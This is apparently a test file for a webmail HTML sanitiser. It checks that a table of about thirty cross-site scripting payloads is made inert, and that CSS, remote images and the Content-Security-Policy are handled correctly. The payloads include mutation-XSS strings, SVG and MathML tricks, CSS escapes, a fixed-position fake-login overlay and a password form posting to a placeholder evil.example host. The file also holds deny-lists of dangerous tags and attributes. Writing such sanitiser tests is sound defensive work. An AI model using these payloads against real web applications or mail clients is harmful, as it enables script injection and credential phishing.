import { describe, expect, test } from "bun:test"
import { parse, type DefaultTreeAdapterMap } from "parse5"
import { sanitizeStyleSheet } from "../src/html/css.ts"
import {
  type ImageRewrite,
  mailDocument,
  parserDifferential,
  sanitizeMailHtml,
} from "../src/html/sanitize.ts"

const ORIGIN = "https://app.example.test/hooks/mail/"

const blocked: ImageRewrite = {
  cid: (id) => (id === "logo@example.org" ? `${ORIGIN}cid/token-for-logo` : null),
  remote: () => null,
}

const proxied: ImageRewrite = {
  cid: blocked.cid,
  remote: (url) => `${ORIGIN}img/${encodeURIComponent(url)}`,
}

type Node = DefaultTreeAdapterMap["childNode"]

/** Every element and attribute a browser builds from the final document (scripting off, as in `sandbox`). */
const browserView = (html: string) => {
  const elements: Array<{ tag: string; namespace: string; attrs: Record<string, string> }> = []
  const walk = (nodes: ReadonlyArray<Node>) => {
    for (const node of nodes) {
      if ("tagName" in node) {
        elements.push({
          tag: node.tagName,
          namespace: node.namespaceURI,
          attrs: Object.fromEntries(node.attrs.map((attr) => [attr.name, attr.value])),
        })
        walk(node.childNodes)
        if (node.tagName === "template" && "content" in node) walk(node.content.childNodes)
      }
    }
  }
  walk(
    parse(mailDocument(sanitizeMailHtml(html, blocked, ORIGIN), ORIGIN), {
      scriptingEnabled: false,
    }).childNodes,
  )
  return elements
}

/** Fails if a browser would build anything that can run code, fetch or escape the frame. */
const expectInert = (html: string) => {
  const elements = browserView(html)
  const body = elements.slice(elements.findIndex((element) => element.tag === "body"))
  for (const element of body) {
    expect(element.namespace).toBe("http://www.w3.org/1999/xhtml")
    expect([
      "script",
      "style",
      "iframe",
      "frame",
      "object",
      "embed",
      "form",
      "input",
      "button",
      "svg",
      "math",
      "base",
      "meta",
      "link",
      "template",
      "noscript",
      "textarea",
      "select",
      "video",
      "audio",
    ]).not.toContain(element.tag)
    for (const [name, value] of Object.entries(element.attrs)) {
      expect(name.startsWith("on")).toBe(false)
      expect([
        "srcset",
        "background",
        "formaction",
        "action",
        "xlink:href",
        "srcdoc",
        "data",
        "ping",
      ]).not.toContain(name)
      if (name === "href") expect(value).toMatch(/^(https?:|mailto:)/)
      if (name === "src")
        expect(value.startsWith(ORIGIN) || value.startsWith("data:image/")).toBe(true)
      if (name === "style") {
        expect(value).not.toMatch(
          /url\s*\(|expression|\\|position\s*:\s*(fixed|absolute|sticky)|behavior|binding/i,
        )
      }
    }
  }
  const head = elements.slice(
    0,
    elements.findIndex((element) => element.tag === "body"),
  )
  expect(
    head
      .filter((element) => element.tag === "meta")
      .map((element) => element.attrs["http-equiv"] ?? element.attrs["name"] ?? "charset"),
  ).toEqual(["charset", "Content-Security-Policy", "referrer"])
}

const ATTACKS: Record<string, string> = {
  "script tag": `<script>alert(1)</script><p>hi</p>`,
  "event handler": `<img src=x onerror=alert(1)><body onload=alert(1)><div onmouseover="alert(1)">x</div>`,
  "javascript link": `<a href="javascript:alert(1)">a</a><a href="jav&#x09;ascript:alert(1)">b</a><a href=" javascript:alert(1)">c</a><a href="JaVaScRiPt:alert(1)">d</a>`,
  "data html link": `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`,
  "vbscript link": `<a href="vbscript:msgbox(1)">x</a>`,
  "mutation XSS via noscript": `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
  "mutation XSS via svg style": `<svg><style><img src=x onerror=alert(1)></style></svg>`,
  "mutation XSS via math mglyph": `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>`,
  "mutation XSS via nested forms": `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`,
  "mutation XSS via comment in attribute": `<!--<img src="--><img src=x onerror=alert(1)//">`,
  "mutation XSS via template": `<template><img src=x onerror=alert(1)></template><div><template><style></template><img src=x onerror=alert(1)></style></div>`,
  "mutation XSS via xmp and textarea": `<xmp><img src=x onerror=alert(1)></xmp><textarea><img src=x onerror=alert(1)></textarea><title><img src=x onerror=alert(1)></title>`,
  "mutation XSS via select": `<select><style><img src=x onerror=alert(1)></style></select>`,
  "svg animate": `<svg><animate attributeName="href" values="javascript:alert(1)" /><a><text x="20" y="20">click</text></a></svg>`,
  "svg set and use": `<svg><set attributeName="onmouseover" to="alert(1)"/><use href="data:image/svg+xml,<svg id='x'><script>alert(1)</script></svg>#x"/></svg>`,
  "svg image": `<svg><image href="https://tracker.example/pixel.png" /></svg>`,
  "mathml href": `<math><maction actiontype="statusline" xlink:href="javascript:alert(1)">x</maction></math>`,
  "css url in style attribute": `<div style="background:url(https://tracker.example/a.png);color:red">x</div><p style="background-image: URL( 'https://e/x' )">y</p>`,
  "css escapes and expression": `<div style="width: expression(alert(1))">x</div><div style="background:u\\rl(https://e/x)">y</div><div style="behavior: url(x.htc); -moz-binding: url(x)">z</div>`,
  "position fixed overlay": `<div style="position:fixed;top:0;left:0;width:100%;height:100%">fake login</div><div style="POSITION: fixed">a</div><div style="position: absolute">b</div><div style="position:sticky">c</div>`,
  "style block with external css": `<style>@import url(https://e/x.css); @font-face{src:url(https://e/f.woff)} body{background:url(//e/x)} .a{position:fixed}</style><p class="a">x</p>`,
  "base tag": `<base href="https://evil.example/"><a href="/path">x</a>`,
  "meta refresh": `<meta http-equiv="refresh" content="0;url=https://evil.example/">`,
  "external stylesheet": `<link rel="stylesheet" href="https://evil.example/x.css"><link rel="import" href="https://e/x">`,
  "nested documents": `<iframe src="https://evil.example"></iframe><iframe srcdoc="<script>alert(1)</script>"></iframe><object data="https://e/x.swf"></object><embed src="https://e/x"><frameset><frame src="https://e"></frameset>`,
  "nested html documents": `<html><head><title>a</title></head><body><html><body onload="alert(1)"><p>inner</p></body></html></body></html>`,
  forms: `<form action="https://evil.example/steal"><input name="password" type="password"><button formaction="https://e">go</button></form>`,
  "srcset and picture": `<picture><source srcset="https://e/a.png"></picture><img srcset="https://e/b.png 2x" src="https://e/c.png">`,
  "table background": `<table background="https://e/bg.png"><tr><td background="https://e/td.png">x</td></tr></table>`,
  "media elements": `<video src="https://e/v.mp4" poster="https://e/p.png"></video><audio src="https://e/a.mp3"></audio>`,
  "protocol-relative image": `<img src="//tracker.example/p.gif">`,
}

describe("mail HTML sanitiser", () => {
  for (const [name, html] of Object.entries(ATTACKS)) {
    test(`neutralises ${name}`, () => {
      expectInert(html)
    })
  }

  test("keeps ordinary mail formatting and safe links", () => {
    const result = sanitizeMailHtml(
      `<table cellpadding="4" style="border-collapse:collapse"><tr><td style="color:#333;padding:4px;font-weight:bold">Hello</td></tr></table>` +
        `<p style="text-align:center;margin:0 auto">Read <a href="https://example.org/a?b=c">more</a> or <a href="mailto:x@example.org">write</a></p>` +
        `<blockquote>quoted</blockquote><img alt="inline" src="data:image/png;base64,iVBORw0KGgo=">`,
      blocked,
      ORIGIN,
    )
    expect(result.textFallback).toBe(false)
    expect(result.body).toContain('<td style="color:#333;padding:4px;font-weight:bold">Hello</td>')
    expect(result.body).toContain(
      'href="https://example.org/a?b=c" target="_blank" rel="noopener noreferrer"',
    )
    expect(result.body).toContain('href="mailto:x@example.org"')
    expect(result.body).toContain("<blockquote>quoted</blockquote>")
    expect(result.body).toContain('src="data:image/png;base64,iVBORw0KGgo="')
  })

  test("maps cid: images to the component's route and leaves unknown ones out", () => {
    const result = sanitizeMailHtml(
      `<img src="cid:logo@example.org"><img src="cid:missing@example.org">`,
      blocked,
      ORIGIN,
    )
    expect(result.body).toBe(`<img src="${ORIGIN}cid/token-for-logo" /><img />`)
  })

  test("replaces and counts remote images until they are allowed, then routes them through the proxy", () => {
    const html = `<img src="https://tracker.example/open.gif" alt="t"><img src="http://cdn.example/a.png"><img src="//cdn.example/b.png">`
    const withheld = sanitizeMailHtml(html, blocked, ORIGIN)
    expect(withheld.remoteImages).toBe(3)
    expect(withheld.blockedImages).toBe(3)
    expect(withheld.body).not.toContain("tracker.example")
    expect(withheld.body).not.toContain("cdn.example")
    const shown = sanitizeMailHtml(html, proxied, ORIGIN)
    expect(shown.blockedImages).toBe(0)
    expect(shown.body).toContain(
      `src="${ORIGIN}img/${encodeURIComponent("https://tracker.example/open.gif")}"`,
    )
    expect(shown.body).toContain(
      `src="${ORIGIN}img/${encodeURIComponent("https://cdn.example/b.png")}"`,
    )
  })

  test("keeps safe CSS from style blocks and drops what fetches or overlays", () => {
    const css = sanitizeStyleSheet(
      `@import url(x.css); .a{color:red;background:url(//e)} .b{position:fixed;margin:0} @media (max-width: 600px){.c{width:100%!important}} @font-face{font-family:x;src:url(f)} .d::after{content:"x"} .e{color:red}`,
    )
    expect(css).toContain(".a{color:red}")
    expect(css).toContain(".b{margin:0}")
    expect(css).toContain("@media (max-width: 600px){.c{width:100%!important}}")
    expect(css).not.toMatch(/@import|url\(|fixed|font-face|content/)
    // Nothing that could close the style element survives, whatever the input.
    expect(
      sanitizeStyleSheet(`.a{color:red} .b{font-family:"</style><script>alert(1)</script>"}`),
    ).not.toContain("<")
    expect(sanitizeStyleSheet(`</style><img src=x onerror=alert(1)>`)).not.toContain("<")
  })

  test("refuses output a browser would parse differently than the sanitiser", () => {
    expect(parserDifferential(`<p>fine</p>`, ORIGIN)).toBeNull()
    expect(parserDifferential(`<svg><a href="javascript:alert(1)"></a></svg>`, ORIGIN)).toContain(
      "namespace",
    )
    expect(parserDifferential(`<img src="https://elsewhere.example/x.png">`, ORIGIN)).toContain(
      "src",
    )
    expect(parserDifferential(`<div onclick="x()"></div>`, ORIGIN)).toContain("attribute")
  })

  test("wraps the body in a document with its own strict Content-Security-Policy", () => {
    const document = mailDocument(sanitizeMailHtml(`<p>hello</p>`, blocked, ORIGIN), ORIGIN)
    expect(document.startsWith("<!doctype html><html><head>")).toBe(true)
    const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(document)?.[1]
    expect(csp?.split("; ")).toEqual([
      "default-src 'none'",
      "script-src 'none'",
      "object-src 'none'",
      `img-src ${ORIGIN} data:`,
      "style-src 'unsafe-inline'",
      "font-src 'none'",
      "form-action 'none'",
      "base-uri 'none'",
    ])
    expect(document).toContain('<meta name="referrer" content="no-referrer">')
    expect(document).toContain("<body><p>hello</p></body>")
  })
})
